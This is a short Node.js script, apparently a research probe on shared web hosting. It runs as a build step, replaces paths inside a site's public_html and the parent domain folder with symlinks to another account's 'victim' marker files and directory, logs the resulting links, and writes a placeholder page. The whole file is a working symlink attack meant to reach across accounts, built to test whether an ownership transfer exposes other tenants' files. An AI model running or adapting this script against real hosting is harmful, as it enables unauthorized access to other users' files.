// hgr research: symlinks inside the website tree before an ownership transfer (targets = other researcher account NSe15 test files)
const fs=require('fs');const path=require('path');
const V='/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/hgrprobe';
const dom=path.resolve('../../..'); const pub=path.join(dom,'public_html');
const L=[[path.join(pub,'x_marker.txt'),V+'/hgr-victim-marker.txt'],[path.join(pub,'x_dir'),V],[path.join(dom,'x_outside_marker.txt'),V+'/hgr-victim-marker.txt'],[path.join(pub,'x_own.txt'),path.join(pub,'index.html')]];
for(const [l,t] of L){try{fs.rmSync(l,{force:true});fs.symlinkSync(t,l)}catch(e){console.log('HGRERR '+l+' '+e.code)}}
console.log('HGRXFER dom='+JSON.stringify(fs.readdirSync(dom))+' pub='+JSON.stringify(fs.readdirSync(pub).map(f=>{try{return f+' -> '+fs.readlinkSync(path.join(pub,f))}catch(e){return f}})));
fs.rmSync('dist',{recursive:true,force:true});fs.mkdirSync('dist');fs.writeFileSync('dist/index.html','<h1>hgr</h1>');
